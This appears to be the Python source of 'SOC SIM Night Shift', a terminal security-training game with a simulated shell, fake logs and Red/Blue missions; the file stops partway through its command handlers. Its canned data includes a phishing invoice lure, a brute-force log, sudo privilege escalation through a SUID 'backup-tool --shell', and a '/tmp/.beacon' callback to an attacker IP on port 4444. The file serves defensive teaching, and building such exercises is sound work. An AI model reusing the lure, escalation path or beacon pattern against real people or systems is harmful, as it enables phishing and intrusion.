#!/usr/bin/env python3
"""
SOC SIM v0.4 — "NIGHT SHIFT"
A terminal SOC learning game. Play BOTH sides of the same attack.
Red Team first (GHOST), then Blue Team (SOC analyst).
Real Linux commands, realistic logs, beginner friendly.
Python 3 stdlib only. Run:  python3 soc.py
No internet needed. All targets are fake in-game hosts.
"""
import os, sys, re, json, shlex, hashlib, random

VERSION = "0.4"
SAVE_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "save.json")
CAMPAIGN_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "campaign.json")
# v0.4 "Live Campaign": Red's actions write campaign.json; Blue reads it.
CAMPAIGN_EVENT_ORDER = [
    {"key": "recon", "label": "Recon scan of halcyon.shop — ports found, Apache version noted"},
    {"key": "phish-sent", "label": "Phish sent to sarah — invoice lure, look-alike domain"},
    {"key": "clicked", "label": "Sarah clicked the link and entered her password"},
    {"key": "login", "label": "SSH login as sarah after failed attempts"},
    {"key": "privesc", "label": "Privilege escalation — sudo/SUID backup-tool to root"},
    {"key": "miner", "label": "Miner started, callback to the attacker"},
    {"key": "contained", "label": "Contained — IP blocked, miner killed, account locked"},
]
ATTACKER_IP_POOL = ["45.148.10.77", "91.203.66.14", "103.75.12.88", "185.220.101.99",
                    "193.32.127.41", "45.155.204.19", "91.240.118.55", "45.142.212.30"]
CALLBACK_PORTS = [4444, 5555, 8080, 9001, 4433, 8443]
MINER_PIDS = [1311, 1320, 1342, 1355, 1368, 1379, 1391]
CANNED_CAMPAIGN = {
    "attacker_ip": "185.220.101.47", "callback_port": 4444, "miner_pid": 1337,
    "target_user": "sarah", "domain": "halcyon-support.net", "lure": "invoice",
    "canned": True, "events_done": [e["key"] for e in CAMPAIGN_EVENT_ORDER],
}
def load_campaign():
    try:
        with open(CAMPAIGN_FILE) as f: c = json.load(f)
        for k in ("attacker_ip", "callback_port", "miner_pid", "target_user", "domain"):
            if k not in c: return None
        return c
    except Exception: return None
def save_campaign(c):
    try:
        with open(CAMPAIGN_FILE, "w") as f: json.dump(c, f, indent=2)
    except Exception: pass
def new_campaign():
    c = {"attacker_ip": random.choice(ATTACKER_IP_POOL),
         "callback_port": random.choice(CALLBACK_PORTS),
         "miner_pid": random.choice(MINER_PIDS),
         "target_user": "sarah", "domain": "halcyon-support.net", "lure": "invoice",
         "canned": False, "events_done": [], "extra": []}
    save_campaign(c)
    return c
def get_campaign():
    c = load_campaign()
    if c is not None: return c
    return json.loads(json.dumps(CANNED_CAMPAIGN))
def record_campaign_event(key):
    c = load_campaign()
    if c is None: return
    done = c.get("events_done", [])
    if key not in done: done.append(key)
    c["events_done"] = [e["key"] for e in CAMPAIGN_EVENT_ORDER if e["key"] in done]
    save_campaign(c)
def record_red(mission_id, sh):
    c = load_campaign()
    if c is None: c = new_campaign()
    done = set(c.get("events_done", []))
    for k in {"R1": ["recon"], "R2": ["phish-sent", "clicked"],
              "R3": ["login", "privesc", "miner"]}.get(mission_id, []):
        done.add(k)
    if mission_id == "R4" and "ipv6-recon" not in c.get("extra", []):
        c.setdefault("extra", []).append("ipv6-recon")
    if mission_id == "R5" and "dns-exfil" not in c.get("extra", []):
        c.setdefault("extra", []).append("dns-exfil")
    if mission_id == "R1" and "nmap_halcyon.shop" in sh.flags:
        c["recon"] = {"ports": [22, 80, 443], "apache": "2.4.49"}
    if mission_id == "R2" and "phish_sent" in sh.flags:
        c["phish"] = {"target": "sarah@halcyon.shop", "lure": "invoice",
                      "domain": c["domain"], "clicked": True}
    if mission_id == "R3":
        c["login"] = {"user": c["target_user"], "failed": 47, "success": "23:41"}
        c["miner"] = {"pid": c["miner_pid"], "port": c["callback_port"], "path": "/tmp/.miner"}
    c["events_done"] = [e["key"] for e in CAMPAIGN_EVENT_ORDER if e["key"] in done]
    save_campaign(c)
def campaign_auth_log(c):
    ip, user = c["attacker_ip"], c["target_user"]
    lines = []
    for i in range(8):
        lines.append(f"Nov 14 09:0{i} halcyon sshd[21{i}]: Accepted password for admin from 10.0.0.12 port 512{i} ssh2")
        lines.append(f"Nov 14 09:1{i} halcyon sshd[21{i}]: Accepted password for sarah from 10.0.0.23 port 523{i} ssh2")
    for i in range(12):
        lines.append(f"Nov 14 22:1{i} halcyon sshd[30{i}]: Failed password for root from 45.33.12.{10+i} port 41{i} ssh2")
    for i in range(47):
        lines.append(f"Nov 14 23:0{i%10} halcyon sshd[41{i}]: Failed password for {user} from {ip} port 600{i} ssh2")
    lines.append(f"Nov 14 23:41 halcyon sshd[4491]: Accepted password for {user} from {ip} port 6044 ssh2")
    lines.append(f"Nov 14 23:42 halcyon sshd[4491]: pam_unix(sshd:session): session opened for user {user} by (uid=0)")
    lines.append("Nov 14 23:44 halcyon sudo: sarah : TTY=pts/0 ; PWD=/home/sarah ; USER=root ; COMMAND=/usr/local/bin/backup-tool --shell")
    lines.append("Nov 14 23:45 halcyon CRON[5120]: (root) CMD (/tmp/.miner --silent)")
    return "\n".join(lines)
def campaign_access_log(c):
    return ACCESS_LOG.replace("185.220.101.47", c["attacker_ip"])
def campaign_ps(c):
    return (PS_OUTPUT.replace("1337", str(c["miner_pid"]))
            .replace("1338", str(c["miner_pid"] + 1))
            .replace("185.220.101.47:4444", "%s:%s" % (c["attacker_ip"], c["callback_port"]))
            .replace("185.220.101.47", c["attacker_ip"]))
def campaign_ss(c):
    return SS_OUTPUT.replace("185.220.101.47:4444", "%s:%s" % (c["attacker_ip"], c["callback_port"]))


# ------------------------------------------------------------------ fake data
AUTH_LOG_LINES = []
def _build_auth_log():
    lines = []
    # normal logins
    for i in range(8):
        lines.append(f"Nov 14 09:0{i} halcyon sshd[21{i}]: Accepted password for admin from 10.0.0.12 port 512{i} ssh2")
        lines.append(f"Nov 14 09:1{i} halcyon sshd[21{i}]: Accepted password for sarah from 10.0.0.23 port 523{i} ssh2")
    # noisy brute force from several IPs
    for i in range(12):
        lines.append(f"Nov 14 22:1{i} halcyon sshd[30{i}]: Failed password for root from 45.33.12.{10+i} port 41{i} ssh2")
    # THE attack: 47 failed, then success, all from 185.220.101.47
    for i in range(47):
        lines.append(f"Nov 14 23:0{i%10} halcyon sshd[41{i}]: Failed password for sarah from 185.220.101.47 port 600{i} ssh2")
    lines.append("Nov 14 23:41 halcyon sshd[4491]: Accepted password for sarah from 185.220.101.47 port 6044 ssh2")
    lines.append("Nov 14 23:42 halcyon sshd[4491]: pam_unix(sshd:session): session opened for user sarah by (uid=0)")
    lines.append("Nov 14 23:44 halcyon sudo: sarah : TTY=pts/0 ; PWD=/home/sarah ; USER=root ; COMMAND=/usr/local/bin/backup-tool --shell")
    lines.append("Nov 14 23:45 halcyon CRON[5120]: (root) CMD (/tmp/.miner --silent)")
    return lines
AUTH_LOG_LINES = _build_auth_log()

ACCESS_LOG = """10.0.0.23 - - [14/Nov/2026:09:12:01] "GET /index.html HTTP/1.1" 200 5123
10.0.0.23 - - [14/Nov/2026:09:12:02] "GET /shop/cart HTTP/1.1" 200 2311
10.0.0.12 - - [14/Nov/2026:10:01:44] "GET /admin/login HTTP/1.1" 200 1882
185.220.101.47 - - [14/Nov/2026:23:12:09] "GET /robots.txt HTTP/1.1" 200 142
185.220.101.47 - - [14/Nov/2026:23:12:11] "GET /.git/config HTTP/1.1" 404 209
185.220.101.47 - - [14/Nov/2026:23:12:14] "POST /admin/login HTTP/1.1" 401 311
185.220.101.47 - - [14/Nov/2026:23:41:02] "GET /admin/dashboard HTTP/1.1" 200 4410
10.0.0.23 - - [14/Nov/2026:23:50:19] "GET /checkout HTTP/1.1" 200 3012"""

PS_OUTPUT = """USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.1  16920  2100 ?        Ss   09:00   0:01 /sbin/init
root       512  0.0  0.2  48320  4100 ?        Ss   09:00   0:03 /usr/sbin/sshd -D
www-data   814  0.1  0.4  91200  8800 ?        S    09:00   0:12 /usr/sbin/apache2 -k start
sarah     1204  0.0  0.1  12340  1900 pts/0    Ss   09:14   0:00 -bash
root      1337  89.0  1.8  201400 18200 ?      R    23:45   4:12 /tmp/.miner --silent
root      1338  0.0  0.1  10200  1200 ?        S    23:45   0:00 /tmp/.beacon 185.220.101.47:4444
www-data  1401  0.0  0.3  90100  7200 ?        S    23:50   0:01 /usr/sbin/apache2 -k start"""

SS_OUTPUT = """Netid State  Recv-Q Send-Q Local Address:Port  Peer Address:Port
tcp   LISTEN 0      4096   0.0.0.0:22         0.0.0.0:*
tcp   LISTEN 0      4096   0.0.0.0:80         0.0.0.0:*
tcp   LISTEN 0      4096   0.0.0.0:443        0.0.0.0:*
tcp   ESTAB  0      0      10.0.0.5:443       10.0.0.23:52310
tcp   ESTAB  0      0      10.0.0.5:4444      185.220.101.47:4444"""

SS6_OUTPUT = """Netid State  Recv-Q Send-Q Local Address:Port  Peer Address:Port
tcp   LISTEN 0      4096   [::]:22               [::]:*
tcp   LISTEN 0      4096   [::]:80               [::]:*
tcp   ESTAB  0      0      [2001:db8::5]:443      [2001:db8:85a3::8a2e:370:7334]:4444"""

NET = {
    "halcyon.shop": {"ip": "10.0.0.5", "whois": "Domain: halcyon.shop\nRegistrar: Example Registrar, Inc.\nCreated: 2021-03-14\nRegistrant: Halcyon Ltd, Portland, OR\nName Server: ns1.halcyon.shop\nName Server: ns2.halcyon.shop",
                     "dig": "halcyon.shop.  300  IN  A  10.0.0.5\nhalcyon.shop.  300  IN  MX  10 mail.halcyon.shop.",
                     "nmap": "Nmap scan report for halcyon.shop (10.0.0.5)\nHost is up (0.012s latency).\n\nPORT    STATE SERVICE  VERSION\n22/tcp  open  ssh      OpenSSH 8.2p1 Ubuntu\n80/tcp  open  http     Apache httpd 2.4.49\n443/tcp open  https    Apache httpd 2.4.49\n\nService detection performed. Apache 2.4.49 is OLD — known CVEs exist for this version."},
    "halcyon-support.net": {"ip": "185.220.101.47", "whois": "Domain: halcyon-support.net\nRegistrar: Cheap Domains R Us\nCreated: 2026-11-13  (YESTERDAY — brand new!)\nRegistrant: Privacy Protected\nName Server: ns1.shady-dns.ru",
                     "dig": "halcyon-support.net.  60  IN  A  185.220.101.47",
                     "nmap": "Nmap scan report for halcyon-support.net (185.220.101.47)\nHost is up.\n\nPORT     STATE SERVICE\n4444/tcp open  unknown  <-- callback / C2 port"},
    "185.220.101.47": {"ip": "185.220.101.47", "whois": "inetnum: 185.220.101.0 - 185.220.101.255\ncountry: RU\nabuse: abuse@shady-host.example  (multiple abuse reports)",
                     "dig": ";; connection timed out; no servers could be reached",
                     "nmap": "Nmap scan report for 185.220.101.47\nHost is up.\n\nPORT     STATE SERVICE\n4444/tcp open  unknown"},
}

EXPLAIN = {
    "ls": "ls — list files in a directory.  ls -l = long format (permissions, owner, size).  ls -la = also show hidden files.",
    "cd": "cd — change directory.  cd .. goes up one level, cd ~ goes home, cd / goes to the root.",
    "cat": "cat <file> — print a whole file. Good for small files: configs, emails, notes.",
    "grep": "grep <pattern> <file> — search for lines containing a pattern.  grep -i = ignore case, grep -v = invert (show lines that DON'T match), grep -c = count matches. SOC analysts live in grep.",
    "sort": "sort — sort lines alphabetically.  sort -n = numeric sort. Often paired: sort | uniq -c",
    "uniq": "uniq -c — collapse duplicate lines and COUNT them. The classic 'who attacked us most?' pipeline is:  grep Failed auth.log | awk '{print $11}' | sort | uniq -c | sort -nr",
    "awk": "awk '{print $1}' — print field 1 of each line (fields split on spaces).  awk -F: '{print $1}' splits on ':' instead. $0 = whole line, $NF = last field.",
    "cut": "cut -d' ' -f1 — cut field 1, using space as the delimiter.  cut -d: -f1,3 = fields 1 and 3, split on ':'.",
    "tail": "tail -n 20 <file> — last 20 lines.  tail -f = follow a live log as it grows. Perfect for watching auth.log during an attack.",
    "head": "head -n 20 <file> — first 20 lines. Good for a quick peek at a big log.",
    "ps": "ps aux — list running processes. Look for weird names, high CPU, or processes in /tmp. In this game PID 1337 is the giveaway.",
    "ss": "ss -tuna — show network connections. ESTAB to a strange foreign IP = a callback / beacon. ss replaced netstat.",
    "nmap": "nmap -sV <host> — scan a host for open ports and service versions. -sV detects versions. Only scan hosts you are allowed to scan!",
    "dig": "dig <domain> — look up DNS. Shows the IP a domain points to. A brand-new domain pointing at a shady IP is a red flag.",
    "whois": "whois <domain> — who registered this domain, and when? Registered yesterday + privacy-protected = suspicious.",
    "ssh": "ssh user@host — log in to a remote machine. If you have the password / key, you're in.",
    "sudo": "sudo -l — list what you are allowed to run as root. A SUID / sudo binary you can run as root is a classic privilege-escalation path.",
    "find": "find / -perm -4000 — find SUID files (run as their owner, often root).  find /var/log -name '*.log' finds log files.",
    "sha256sum": "sha256sum <file> — the file's fingerprint. Compare it to a known-good hash (VirusTotal / vendor site). If it differs, the file changed or is malware.",
    "curl": "curl -I <url> — fetch just the headers of a web page. Safe way to peek at a suspicious link without opening it in a browser.",
    "iptables": "iptables -A INPUT -s <IP> -j DROP — block an IP at the firewall. First step of containment.",
    "kill": "kill <PID> — stop a running process by its PID (see ps aux). Kill the malware process after you find it.",
    "history": "history — commands you have already typed. Great for remembering what you did during an incident.",
    "severity": "Severity = impact x likelihood. CRITICAL: active attack, data at risk, act now. HIGH: likely attack, contain soon. MEDIUM: suspicious, investigate today. LOW: expected noise, check when free. Triage CRITICAL first — order matters.",
    "false-positive": "A false positive is an alert on LEGIT activity: a backup at 3am, an admin travelling, a scheduled scanner. They are not mistakes in the data — they are alerts without context. Tuning means teaching the rule what 'normal' looks like.",
    "ioc": "IOC = Indicator of Compromise: a specific IP, domain, hash or filename from a known attack. Precise, fast — and brittle. Change one character and the IOC is useless. Use IOCs to hunt, not as your only defence.",
    "behavioural": "Behavioural detection looks for WHAT the attacker does, not WHO they are: many failures then a success, a process running from /tmp, a user getting a shell they never use. Harder to write, but it survives IP and domain changes.",
    "mitre": "MITRE ATT&CK is a shared catalogue of attacker tactics and techniques (T-numbers). Mapping an incident to ATT&CK turns 'someone phished Sarah' into T1566.001 + T1078 — a report any SOC in the world can read.",
    "triage": "Triage = decide what an alert IS, in order: read the evidence, check the logs, then call it true-positive (real attack, escalate) or false-positive (legit, close). Never close what you haven't investigated.",
    "campaign": "campaign — show what Red has done so far in this campaign (Red side only). campaign new starts a fresh campaign with a new attacker IP. Blue never sees it — that would spoil the investigation.",
    "indicators": "indicators <ip> <domain> <user> <pid> <port> — name the five IOCs from the evidence. All five must match the campaign, or the report gets sent back.",
    "report": "report — write the incident report section by section. It is graded: it must name the real IP, domain, user, PID and port, and cover the attack from recon to containment.",
}

def banner():
    print(r"""
  ____   ___   ____    ____ ___ __  __
 / ___| / _ \ / ___|  / ___|_ _|  \/  |
 \___ \| | | | |      \___ \| || |\/| |
  ___) | |_| | |___   ___) | || |  | |
 |____/ \___/ \____| |____/___|_|  |_|
        N I G H T   S H I F T  v0.4
  Red Team  x  Blue Team  —  learn real SOC skills
  Type 'help' in a mission for commands. 'hint' for a lesson.
""")

# ------------------------------------------------------------------ virtual FS
class FS:
    def __init__(self):
        self.files = {}
        self.dirs = set(["/", "/home", "/home/ghost", "/home/analyst", "/home/sarah",
                         "/home/ghost/osint", "/home/ghost/templates", "/home/ghost/loot",
                         "/home/analyst/inbox", "/home/analyst/quarantine",
                         "/var", "/var/log", "/var/log/apache2", "/tmp", "/root",
                         "/usr", "/usr/local", "/usr/local/bin", "/etc"])
        self.put("/home/ghost/targets.txt",
            "TARGET (rules of engagement — you may ONLY test this one):\n\nhalcyon.shop\n\nScope: halcyon.shop only. No other hosts. No denial-of-service.\nClient: Halcyon Ltd — online store, Black Friday weekend.\n")
        self.put("/home/ghost/osint/company.txt",
            "HALCYON LTD — OSINT notes\nStore: halcyon.shop — Apache 2.4.49 (old!)\nStaff on LinkedIn: Sarah Chen (Finance), Mike Okafor (IT), Priya Nair (Support)\nSarah posts a lot about invoices. She opens every invoice email fast.\n")
        self.put("/home/ghost/osint/employees.txt",
            "name,role,email\nSarah Chen,Finance,sarah@halcyon.shop\nMike Okafor,IT,mike@halcyon.shop\nPriya Nair,Support,priya@halcyon.shop\n")
        self.put("/home/ghost/templates/invoice.txt",
            "Subject: URGENT: Overdue Invoice #4471 — Action Required\n\nHi Sarah,\n\nYour invoice #4471 is overdue. Please review it here:\nhttp://halcyon-support.net/invoice/4471\n\nHalcyon Billing Team\n")
        self.put("/home/analyst/inbox/urgent-invoice.eml",
            "From: billing@halcyon-support.net\nTo: sarah@halcyon.shop\nSubject: URGENT: Overdue Invoice #4471 — Action Required\nDate: Fri, 14 Nov 2026 22:58:00 +0000\nReceived: from mail.halcyon-support.net (185.220.101.47) by mail.halcyon.shop\nX-Mailer: GoPhish v0.12\n\nHi Sarah,\n\nYour invoice #4471 is overdue. Please review it here:\nhttp://halcyon-support.net/invoice/4471\n\nHalcyon Billing Team\n")
        self.put("/home/analyst/inbox/order-confirmation.eml",
            "From: orders@halcyon.shop\nTo: sarah@halcyon.shop\nSubject: Your order #8812 has shipped\nDate: Fri, 14 Nov 2026 09:02:00 +0000\nReceived: from mail.halcyon.shop (10.0.0.5) by mail.halcyon.shop\n\nHi Sarah, your order #8812 shipped today. Track it at https://halcyon.shop/track/8812\n")
        self.put("/var/log/auth.log", "\n".join(AUTH_LOG_LINES))
        self.put("/var/log/apache2/access.log", ACCESS_LOG)
        self.put("/home/sarah/notes.txt",
            "Sarah's notes:\n- Change my password soon, it's been Summer2026! for ages\n- Finance shared drive: //files/invoices\n- I clicked an invoice link last night, it asked me to log in again??\n")
        self.put("/usr/local/bin/backup-tool", "#!/bin/sh\n# Halcyon backup tool — SUID root (owner: root, mode 4755)\n# --shell drops to a root shell (known misconfiguration — training vuln)\n# Usage: backup-tool --shell\n")
        self.put("/etc/passwd",
            "root:x:0:0:root:/root:/bin/bash\nsarah:x:1001:1001:Sarah Chen:/home/sarah:/bin/bash\nmike:x:1002:1002:Mike Okafor:/home/mike:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n")
        self.put("/tmp/.miner", "ELF binary — fake miner (training file, not real malware)\n")
    def put(self, path, content):
        self.files[path] = content
        # ensure parent dirs exist
        p = os.path.dirname(path)
        while p and p not in self.dirs:
            self.dirs.add(p); p = os.path.dirname(p)
    def is_dir(self, p): return p in self.dirs
    def is_file(self, p): return p in self.files
    def listdir(self, p):
        out = set()
        for d in self.dirs:
            if os.path.dirname(d) == p and d != p: out.add(os.path.basename(d) + "/")
        for f in self.files:
            if os.path.dirname(f) == p: out.add(os.path.basename(f))
        return sorted(out)
    def read(self, p): return self.files.get(p)


# ------------------------------------------------------------------ shell
class Shell:
    def __init__(self, user, host, cwd, fs):
        self.user, self.host, self.cwd, self.fs = user, host, cwd, fs
        self.is_root = (user == "root")
        self.history = []
        self.cmd_log = []           # (lowercase line, output lines) — objectives check OUTPUT, not just typing
        self.executed = []          # normalised command lines, for objective checks
        self.flags = set()          # game flags, e.g. 'phish_sent', 'blocked_ip'
        self.killed = set()
        self.alerts = {}            # id -> {sev, title, real(bool), evidence, triaged, verdict}
        self.triage_order = []      # alert ids in the order first triaged
        self.rules = {}             # name -> {kind, pattern, hits}
        self.mitre_map = {}         # event -> technique id
        self.blocked_ips = set()
        self.locked_users = set()
        self.variant = None
        self.variant_ip = None
        self.variant_user = None
        self.variant_pid = None
    def prompt(self):
        who = "root" if self.is_root else self.user
        return f"{who}@{self.host}:{self.cwd}$ "
    def resolve(self, path):
        if not path: return self.cwd
        if path.startswith("/"): p = path
        elif path == "~": p = "/home/" + self.user if self.user in ("ghost", "analyst", "sarah") else "/root"
        elif path.startswith("~/"): p = "/home/" + self.user + path[1:]
        else: p = os.path.join(self.cwd, path)
        return os.path.normpath(p)
    def has_cmd(self, *subs):
        joined = "\n".join(self.executed)
        return all(s.lower() in joined for s in subs)
    def run(self, line):
        line = line.strip()
        if not line: return []
        self.history.append(line)
        self.executed.append(line.lower())
        # pipes
        parts = [p.strip() for p in line.split("|")]
        stdin = None
        out = []
        for i, part in enumerate(parts):
            out, stdin = self._run_one(part, stdin), out
            # _run_one returns output lines; feed as stdin to next
            stdin = out
        out = out or []
        self.cmd_log.append((line.lower(), list(out)))
        return out
    def _run_one(self, part, stdin):
        # redirection:  cmd > file  /  cmd >> file / echo ... > file
        redirect, append = None, False
        m = re.search(r'\s*(>>|>)\s*(\S+)\s*$', part)
        if m and not part.strip().startswith("echo"):
            redirect, append = self.resolve(m.group(2)), m.group(1) == ">>"
            part = part[:m.start()].strip()
        elif m and part.strip().startswith("echo"):
            redirect, append = self.resolve(m.group(2)), m.group(1) == ">>"
            part = part[:m.start()].strip()
        try:
            toks = shlex.split(part)
        except ValueError:
            return ["(could not parse that line — check your quotes)"]
        if not toks: return []
        cmd, args = toks[0], toks[1:]
        fn = getattr(self, "cmd_" + cmd.replace("-", "_"), None)
        if fn is None:
            # allow ./backup-tool etc
            if cmd in ("./backup-tool", "/usr/local/bin/backup-tool", "backup-tool"):
                return self.cmd_backup_tool(args, stdin)
            return [f"{cmd}: command not found — type 'help' for commands this sim knows"]
        try:
            out = fn(args, stdin)
        except Exception as e:
            return [f"{cmd}: couldn't run that ({e}). Check your arguments — try 'explain {cmd}'."]
        if redirect:
            text = "\n".join(out)
            if append and self.fs.is_file(redirect):
                self.fs.put(redirect, self.fs.read(redirect) + "\n" + text)
            else:
                self.fs.put(redirect, text)
            if redirect == "/root/flag.txt" or redirect.endswith("/flag.txt"):
                self.flags.add("flag_planted")
            if "flag" in (redirect or "") and "pwned" in text.lower():
                self.flags.add("flag_planted")
            return []
        return out

    # -- basic fs commands -------------------------------------------------
    def cmd_ls(self, a, stdin):
        path = self.resolve(a[-1]) if a and not a[-1].startswith("-") else self.cwd
        if self.fs.is_file(path): return [os.path.basename(path)]
        if not self.fs.is_dir(path): return [f"ls: cannot access '{a[-1]}': No such file or directory"]
        items = self.fs.listdir(path)
        if "-l" in a or "-la" in a:
            lines = []
            for it in items:
                full = os.path.join(path, it.rstrip("/"))
                if it.endswith("/"): lines.append(f"drwxr-xr-x 2 {self.user} {self.user} 4096 Nov 14 09:00 {it}")
                else:
                    size = len(self.fs.read(full) or "")
                    lines.append(f"-rw-r--r-- 1 {self.user} {self.user} {size:5d} Nov 14 09:00 {it}")
            return lines
        return ["  ".join(items)] if items else []
    def cmd_pwd(self, a, stdin): return [self.cwd]
    def cmd_cd(self, a, stdin):
        if not a: self.cwd = "/home/" + self.user if self.user != "root" else "/root"; return []
        p = self.resolve(a[0])
        if self.fs.is_dir(p): self.cwd = p; return []
        if self.fs.is_file(p): return [f"cd: not a directory: {a[0]}"]
        return [f"cd: no such file or directory: {a[0]}"]
    def cmd_cat(self, a, stdin):
        files = [x for x in a if not x.startswith("-")]
        if not files and stdin is not None: return stdin
        out = []
        for f in files:
            p = self.resolve(f)
            if self.fs.is_file(p): out += self.fs.read(p).splitlines()
            else: out.append(f"cat: {f}: No such file or directory")
        return out
    def _to_int(self, txt, default=10):
        try: return int(txt)
        except (ValueError, TypeError): return None
    def cmd_head(self, a, stdin):
        n = 10
        files = []
        for i, x in enumerate(a):
            if x == "-n" and i+1 < len(a):
                v = self._to_int(a[i+1])
                if v is None: return ["head: invalid number of lines — try: head -n 20 <file>"]
                n = v
            elif x.startswith("-n"):
                v = self._to_int(x[2:])
                if v is None: return ["head: invalid number of lines — try: head -n 20 <file>"]
                n = v
            elif x.startswith("-") and x[1:].isdigit(): n = int(x[1:])
            elif not x.startswith("-"): files.append(x)
        lines = stdin if stdin is not None else []
        if files:
            lines = []
            for f in files:
                p = self.resolve(f)
                lines += self.fs.read(p).splitlines() if self.fs.is_file(p) else [f"head: {f}: No such file or directory"]
        return lines[:n]
    def cmd_tail(self, a, stdin):
        n = 10
        files = []
        for i, x in enumerate(a):
            if x == "-n" and i+1 < len(a):
                v = self._to_int(a[i+1])
                if v is None: return ["tail: invalid number of lines — try: tail -n 20 <file>"]
                n = v
            elif x.startswith("-n"):
                v = self._to_int(x[2:])
                if v is None: return ["tail: invalid number of lines — try: tail -n 20 <file>"]
                n = v
            elif x.startswith("-") and x[1:].isdigit(): n = int(x[1:])
            elif x == "-f": pass
            elif not x.startswith("-"): files.append(x)
        lines = stdin if stdin is not None else []
        if files:
            lines = []
            for f in files:
                p = self.resolve(f)
                lines += self.fs.read(p).splitlines() if self.fs.is_file(p) else [f"tail: {f}: No such file or directory"]
        return lines[-n:] if n else lines
    def cmd_echo(self, a, stdin):
        return [" ".join(a)]
    def cmd_wc(self, a, stdin):
        lines = stdin if stdin is not None else []
        if not stdin:
            for f in [x for x in a if not x.startswith("-")]:
                p = self.resolve(f)
                if self.fs.is_file(p): lines = self.fs.read(p).splitlines()
        if "-l" in a: return [str(len(lines))]
        if "-w" in a: return [str(sum(len(l.split()) for l in lines))]
        return [f"{len(lines)} {sum(len(l.split()) for l in lines)} {sum(len(l)+1 for l in lines)}"]
    def cmd_sort(self, a, stdin):
        lines = list(stdin or [])
        flagstr = "".join(x for x in a if x.startswith("-"))
        numeric, rev = "n" in flagstr, "r" in flagstr
        if numeric:
            def keyfn(l):
                m = re.search(r'\d+', l); return int(m.group()) if m else 0
            lines.sort(key=keyfn, reverse=rev)
        else:
            lines.sort(reverse=rev)
        if "u" in flagstr:
            lines = list(dict.fromkeys(lines))
        return lines
    def cmd_uniq(self, a, stdin):
        lines = stdin or []
        if "-c" in a:
            out, prev, cnt = [], None, 0
            for l in lines + [None]:
                if l == prev: cnt += 1
                else:
                    if prev is not None: out.append(f"{cnt:7d} {prev}")
                    prev, cnt = l, 1
            return out
        return list(dict.fromkeys(lines))
    def cmd_grep(self, a, stdin):
        flags = [x for x in a if x.startswith("-")]
        rest = [x for x in a if not x.startswith("-")]
        if not rest: return ["usage: grep [options] <pattern> [file...]"]
        pat = rest[0]; files = rest[1:]
        lines = stdin if stdin is not None else []
        if files:
            lines = []
            for f in files:
                p = self.resolve(f)
                if self.fs.is_file(p): lines += self.fs.read(p).splitlines()
                else: lines.append(f"grep: {f}: No such file or directory")
        try: rx = re.compile(pat, re.I if "-i" in flags or "i" in "".join(flags) else 0)
        except re.error: rx = re.compile(re.escape(pat))
        out = []
        count = 0
        for i, l in enumerate(lines):
            hit = bool(rx.search(l))
            if "-v" in flags: hit = not hit
            if hit:
                count += 1
                out.append(f"{i+1}:{l}" if "-n" in flags else l)
        if "-c" in flags: return [str(count)]
        return out
    def cmd_cut(self, a, stdin):
        delim, fields = " ", []
        for i, x in enumerate(a):
            if x == "-d" and i+1 < len(a): delim = a[i+1].strip("'\"")
            elif x.startswith("-d"): delim = x[2:].strip("'\"")
            elif x == "-f" and i+1 < len(a): fields = a[i+1].split(",")
            elif x.startswith("-f"): fields = x[2:].split(",")
        lines = stdin or []
        out = []
        for l in lines:
            parts = l.split(delim) if delim != " " else l.split()
            sel = []
            for f in fields:
                try:
                    if "-" in f:
                        s, e = f.split("-"); sel += parts[int(s)-1:int(e)]
                    elif f.isdigit() and int(f) <= len(parts): sel.append(parts[int(f)-1])
                except (ValueError, IndexError):
                    return ["cut: invalid field — try: cut -d' ' -f1"]
            out.append(delim.join(sel))
        return out
    def cmd_awk(self, a, stdin):
        prog, sep = "", None
        for i, x in enumerate(a):
            if x == "-F" and i+1 < len(a): sep = a[i+1]
            elif x.startswith("{") or x.startswith("/"): prog = x
            elif "{" in x: prog = x
        lines = stdin or []
        if not prog: return lines
        m = re.search(r'\{print\s+([^}]+)\}', prog)
        if not m: return lines
        expr = m.group(1).strip()
        # optional /pattern/ filter before {
        filt = None
        fm = re.match(r'/([^/]+)/', prog)
        if fm: filt = fm.group(1)
        out = []
        for l in lines:
            if filt and filt not in l: continue
            parts = l.split(sep) if sep else l.split()
            def field(tok):
                tok = tok.strip()
                if tok == "$0": return l
                if tok == "$NF": return parts[-1] if parts else ""
                if tok.startswith("$") and tok[1:].isdigit():
                    idx = int(tok[1:])-1
                    return parts[idx] if 0 <= idx < len(parts) else ""
                return tok.strip('"\'')
            vals = [field(t) for t in expr.split(",")]
            out.append(" ".join(vals) if "," in expr else "".join(vals) if len(vals) == 1 else " ".join(vals))
        return out
    def cmd_find(self, a, stdin):
        start = self.resolve(a[0]) if a and not a[0].startswith("-") else "/"
        if "-perm" in a and "-4000" in a:
            return ["/usr/local/bin/backup-tool"]
        if "-name" in a:
            idx = a.index("-name")
            if idx + 1 >= len(a): return ["find: missing argument to -name — try: find /var/log -name '*.log'"]
            pat = a[idx+1].strip("'\"*")
            hits = [f for f in self.fs.files if f.startswith(start) and pat in os.path.basename(f)]
            hits += [d for d in self.fs.dirs if d.startswith(start) and pat in os.path.basename(d)]
            return sorted(hits) or ["(no matches)"]
        # generic: list files under start
        return sorted([f for f in self.fs.files if f.startswith(start)][:20])
    def cmd_touch(self, a, stdin):
        for f in [x for x in a if not x.startswith("-")]:
            p = self.resolve(f)
            if not self.fs.is_file(p): self.fs.put(p, "")
        return []
    def cmd_mkdir(self, a, stdin):
        for f in [x for x in a if not x.startswith("-")]:
            self.fs.dirs.add(self.resolve(f))
        return []
    def cmd_cp(self, a, stdin):
        files = [x for x in a if not x.startswith("-")]
        if len(files) < 2: return ["usage: cp <source> <dest>"]
        src, dst = self.resolve(files[0]), self.resolve(files[1])
        if self.fs.is_file(src):
            if self.fs.is_dir(dst): dst = os.path.join(dst, os.path.basename(src))
            self.fs.put(dst, self.fs.read(src)); return []
        return [f"cp: cannot stat '{files[0]}': No such file or directory"]
    def cmd_mv(self, a, stdin):
        files = [x for x in a if not x.startswith("-")]
        if len(files) < 2: return ["usage: mv <source> <dest>"]
        src, dst = self.resolve(files[0]), self.resolve(files[1])
        if self.fs.is_file(src):
            if self.fs.is_dir(dst): dst = os.path.join(dst, os.path.basename(src))
            self.fs.put(dst, self.fs.read(src)); del self.fs.files[src]
            if "quarantine" in dst: self.flags.add("quarantined")
            return []
